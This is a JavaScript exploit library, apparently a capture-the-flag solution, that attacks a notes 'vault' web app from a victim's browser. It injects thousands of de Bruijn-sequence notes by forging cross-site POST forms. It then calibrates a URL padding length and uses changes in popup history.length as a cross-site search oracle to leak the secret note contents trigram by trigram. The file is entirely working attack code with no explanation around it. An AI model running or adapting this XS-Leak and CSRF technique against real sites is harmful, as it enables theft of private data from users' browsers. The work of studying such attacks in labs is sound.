// Gift Wrapper oracle library (runs in the reviewer browser on the cache origin)
// Requires: a popup window factory and the vault base URL.
(function (root) {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  // ---------- de Bruijn cover ----------
  function deBruijn(k, n) {
    const a = new Array(k * n).fill(0);
    const seq = [];
    (function db(t, p) {
      if (t > n) {
        if (n % p === 0) for (let j = 1; j <= p; j++) seq.push(a[j]);
      } else {
        a[t] = a[t - p];
        db(t + 1, p);
        for (let j = a[t - p] + 1; j < k; j++) { a[t] = j; db(t + 1, t); }
      }
    })(1, 1);
    return seq;
  }

  function splitCover(seq, noteLen, alphabet) {
    const L = seq.length, step = noteLen - 2, notes = [];
    for (let start = 0; start < L; start += step) {
      let s = '';
      for (let i = 0; i < noteLen; i++) s += alphabet[seq[(start + i) % L]];
      notes.push(s);
      if (start + step >= L) break;
    }
    return notes;
  }

  function buildCover(alphabet, lens) {
    const seq = deBruijn(alphabet.length, 3);
    let notes = [];
    for (const l of lens) notes = notes.concat(splitCover(seq, l, alphabet));
    return notes;
  }

  function trigramSums(notes) {
    const sums = new Map();
    for (const note of notes) {
      const seen = new Set();
      for (let i = 0; i + 3 <= note.length; i++) seen.add(note.slice(i, i + 3));
      for (const g of seen) sums.set(g, (sums.get(g) || 0) + note.length);
    }
    return sums;
  }

  // ---------- browser oracle ----------
  function makeOracle(opts) {
    const {
      vault,               // e.g. 'http://vault:3000'
      alphabet,
      coverLens = [761, 761, 762],
      getPopup,
      log = () => {},
      navWait = 800,
      backWait = 300,
      settleWait = 100,
      maxTestWait = 0,
    } = opts;

    let notes = null, sums = null, anomalous = null;
    let Lbase = null, qbaseLen = 1;

    function ensureCover() {
      if (!notes) {
        notes = buildCover(alphabet, coverLens);
        sums = trigramSums(notes);
        anomalous = new Set();
        for (const [g, s] of sums) if (s !== 2284) anomalous.add(g);
        log('cover notes=' + notes.length + ' anomalous=' + anomalous.size);
      }
      return notes;
    }

    function randSuffix() {
      return Math.random().toString(36).slice(2, 8).padEnd(6, 'x');
    }

    let warmed = false;
    async function measure(q, L, w) {
      if (!warmed) { await sleep(400); warmed = true; }
      const url = vault + '/?query=' + encodeURIComponent(q) + '&pad=' + 'P'.repeat(L) + '&r=' + randSuffix();
      w.location = 'about:blank';
      await sleep(settleWait);
      const h0 = w.history.length;
      w.location = url; await sleep(navWait);
      w.location = url; await sleep(navWait);
      w.location = 'about:blank'; await sleep(backWait);
      return w.history.length - h0;
    }

    let calState = null;
    async function calInit(lo, hi) {
      calState = { lo: lo || 14000, hi: hi || 16800, d0: null };
      const w = getPopup();
      calState.d0 = await measure('~', calState.lo, w);
      return { lo: calState.lo, hi: calState.hi, d0: calState.d0 };
    }
    async function calStep(n) {
      const w = getPopup();
      for (let i = 0; i < n && calState.hi - calState.lo > 1; i++) {
        const mid = (calState.lo + calState.hi) >> 1;
        const d = await measure('~', mid, w);
        if (d === 3) calState.lo = mid; else calState.hi = mid;
      }
      return { lo: calState.lo, hi: calState.hi, done: calState.hi - calState.lo <= 1 };
    }
    function calResult() { Lbase = calState.lo; qbaseLen = 1; return Lbase; }
    function setPad(l, qlen) { Lbase = l; qbaseLen = qlen || 1; return Lbase; }

    async function calibrate() {
      let lo = 14000, hi = 16800;
      const w = getPopup();
      const d0 = await measure('~', lo, w);
      if (d0 !== 3) return { error: 'calibrate low not 3: ' + d0 };
      while (hi - lo > 1) {
        const mid = (lo + hi) >> 1;
        const d = await measure('~', mid, w);
        if (d === 3) lo = mid; else hi = mid;
      }
      Lbase = lo; qbaseLen = 1;
      log('calibrated L=' + Lbase);
      return { L: Lbase };
    }

    async function test(q) {
      if (!sums) ensureCover();
      if (q.length === 3 && anomalous.has(q)) return 'anomalous';
      const w = getPopup();
      const L = Lbase - (q.length - qbaseLen);
      let d = await measure(q, L, w);
      if (d !== 2 && d !== 3) {
        log('retry ' + q + ' first=' + d);
        await sleep(200);
        d = await measure(q, L + 1, w);
        log('retry2 ' + q + ' = ' + d);
      }
      return d;
    }

    async function inject(note) {
      const w = getPopup();
      w.location = 'about:blank'; await sleep(30);
      const d = w.document;
      d.open();
      d.write('<!doctype html><form method="POST" action="' + vault + '/new"><input name="note" value="' + note.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></form>');
      d.close();
      d.forms[0].submit();
      await sleep(20);
      try { w.location = 'about:blank'; } catch (e) {}
    }

    async function injectAll(list, onProgress) {
      for (let i = 0; i < list.length; i++) {
        await inject(list[i]);
        if (onProgress && i % 100 === 0) onProgress(i);
      }
    }

    return { ensureCover, calibrate, calInit, calStep, calResult, setPad, test, inject, injectAll, notes: () => notes, sums: () => sums, anomalous: () => anomalous, measure };
  }

  root.GWOracle = { makeOracle, buildCover, trigramSums, deBruijn, sleep };
})(typeof window !== 'undefined' ? window : globalThis);
